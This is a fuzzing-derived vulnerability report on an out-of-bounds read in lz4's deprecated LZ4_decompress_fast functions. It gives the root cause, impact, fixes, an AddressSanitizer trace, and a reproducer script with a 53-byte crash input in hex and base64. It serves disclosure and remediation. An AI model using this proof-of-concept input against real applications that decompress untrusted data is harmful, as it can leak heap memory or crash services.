# lz4

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-125
**Upstream report**: [#1783](https://github.com/lz4/lz4/issues/1783)
**Evidence type**: ASAN

---


## Finding 1: Input-side heap out-of-bounds read in LZ4_decompress_unsafe_generic reachable via the deprecated LZ4_decompress_fast* APIs (CWE-125)

- **Severity**: medium
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `lib/lz4.c:1908 in LZ4_decompress_unsafe_generic (also 1864 read_long_length_no_check, 1899 token read, 1921 LZ4_readLE16)`

**Root cause.** LZ4_decompress_fast / LZ4_decompress_fast_usingDict are deprecated, unsafe decompression entry points (lib/lz4.h marks them "deprecated and unsafe") that both funnel into LZ4_decompress_unsafe_generic (lib/lz4.c:1879). That function "does not know the input size and presumes the input is well formed": its decode loop never checks that the read pointer `ip` stays inside the src buffer when reading the token byte (lz4.c:1899), extending long literal/match lengths via read_long_length_no_check (lz4.c:1861/1905/1926, a do-while that accumulates 255s until a non-255 byte with no boundary check), bulk-copying literals (LZ4_memmove(op,ip,ll), lz4.c:1908), or reading the match offset (LZ4_readLE16(ip), lz4.c:1921). Feeding it an untrusted LZ4 block therefore causes an input-side heap out-of-bounds read (ASAN heap-buffer-overflow; reported as use-after-poison under libAFLDriver's 1MB input buffer with its tail poisoned, which is semantically equivalent). The safe entry LZ4_decompress_safe uses read_variable_length with an ilimit boundary check and 32-bit overflow detection; the unsafe variant has neither.

**Impact.** 1) Information disclosure: the over-read can span hundreds of bytes (largest observed READ of size 339); bytes read past the src buffer are copied into the output buffer dst as literal bytes, leaking adjacent heap contents into the decompressed result. 2) Denial of service: under ASAN/hardened builds it aborts immediately (SIGABRT, all 46 crashes observed); in non-ASAN production builds read_long_length_no_check's do-while can keep over-reading until a segfault. 3) No direct remote code execution: all 46 crashes are READS, no WRITE was observed, and the output side is still guarded by the (oend-op)<ll/<ml checks. 4) Attack surface: any application that passes untrusted data to the LZ4_decompress_fast family (deprecated but still used by legacy code and third-party bindings) is affected.

**Remediation.** Library side: make LZ4_decompress_unsafe_generic input-boundary aware (add an ilimit parameter) and make read_long_length_no_check, the LZ4_readLE16 offset read, and the LZ4_memmove copy all return safely once ip passes the end of src; or remove the LZ4_decompress_fast family entirely as planned for v2.0. User side: migrate to LZ4_decompress_safe / LZ4_decompress_safe_partial (or the _usingDict variants) and never feed untrusted input to the LZ4_decompress_fast family; forbid new calls to these two deprecated APIs in code review.

**Reproduction.**

- PoC file: `afl_crashes_round6/id:000000,sig:06,src:000007,time:21,execs:7886,op:havoc,rep:1 (53 bytes); same root cause also reached by verify/crash_inputside_oob_read_unsafe_generic (64 bytes)`
- Exit code: `-6`

```
=================================================================
==2150365==ERROR: AddressSanitizer: use-after-poison on address 0x7bf74a8c4835 at pc 0x56164d8ebe33 bp 0x7fff80cc19d0 sp 0x7fff80cc1190
READ of size 49 at 0x7bf74a8c4835 thread T0
    #0 0x56164d8ebe32 in __asan_memmove /src/llvm-project/compiler-rt/lib/asan/asan_interceptors_memintrinsics.cpp:71:3
    #1 0x56164d98a3ed in LZ4_decompress_unsafe_generic /src/lz4/lib/lz4.c:1908:13
    #2 0x56164d98a3ed in LZ4_decompress_fast /src/lz4/lib/lz4.c:2490:12
    #3 0x56164d9309ae in LLVMFuzzerTestOneInput /src/lz4/harness.c:131:5
    #4 0x56164da31319 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
0x7bf74a8c4835 is located 53 bytes inside of 1048576-byte region [0x7bf74a8c4800,0x7bf74a9c4800)
allocated by thread T0 here:
    #0 0x56164d8edc34 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x56164da31251 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:233:41
SUMMARY: AddressSanitizer: use-after-poison /src/lz4/lib/lz4.c:1908:13 in LZ4_decompress_unsafe_generic
Shadow bytes around the buggy address:
  ...
=>0x7bf74a8c4800: 00 00 00 00 00 00[05]f7 f7 f7 f7 f7 f7 f7 f7 f7
==2150365==ABORTING
--- minimal standalone driver (clang ASAN, exact malloc) reproduces as heap-buffer-overflow ---
==2152884==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x606000000115 at pc 0x555b620ea8ef
READ of size 49 at 0x606000000115 thread T0
    #1 ... in LZ4_decompress_unsafe_generic lib/lz4.c:1908:13
    #2 ... in LZ4_decompress_fast lib/lz4.c:2490:12
0x606000000115 is located 0 bytes to the right of 53-byte region [0x6060000000e0,0x606000000115)
SUMMARY: AddressSanitizer: heap-buffer-overflow lib/lz4.c:1908:13 in LZ4_decompress_unsafe_generic
```

**Reproducer command.**

```bash
#!/usr/bin/env bash
# standalone reproduction of the LZ4_decompress_fast* input-side OOB read (CWE-125) -- runs on any machine, not depending on this server.
set -e
# 0) prepare the LZ4 source (v1.10.0, with vulnerable HEAD 0774d05):
#    git clone https://github.com/lz4/lz4.git && cd lz4 && git checkout <v1.10.0 / HEAD 0774d05>
# 1) save the POC (trigger_paths[0] id:000000, 53 bytes):
printf '\xbb\x0c\x61\xdb\x57\xe9\xff\xff\xff\x22\x22\x4d\x18\x64\x40\x49\x0c\x02\x00\x00\x00\x00\x50\x2a\x4d\x18\x04\x00\x00\x00\xde\xad\xbe\xef\x04\x22\x4d\x18\x40\x40\xc0\x00\x00\x00\x00\x50\x2a\x4d\x18\x00\x00\x00\x00' > poc.bin
#    (or with base64: echo uwxh21fp////IiJNGGRASQwCAAAAAFAqTRgEAAAA3q2+7wQiTRhAQMAAAAAAUCpNGAAAAAA= | base64 -d > poc.bin)
# 2) save the repro2.c embedded in the exploitation section as repro2.c, then compile:
#    clang -fsanitize=address,undefined -fno-sanitize-recover=all -O1 -g -fno-omit-frame-pointer \
#          -I./lib repro2.c ./lib/lz4.c -o repro2
# 3) run (expected to print heap-buffer-overflow READ of size 49, exit code 134 = SIGABRT):
ASAN_OPTIONS=abort_on_error=1:detect_leaks=0 ./repro2 poc.bin
# if using the full fuzz binary (libAFLDriver/libFuzzer build, 1MB input buffer + poison tail):
#   ./lz4_decomp_fuzzer poc.bin   # reports use-after-poison, equivalent evidence; build see oss-fuzz-build.sh (AFL++ 4.34a + ASAN+UBSAN)
```

---
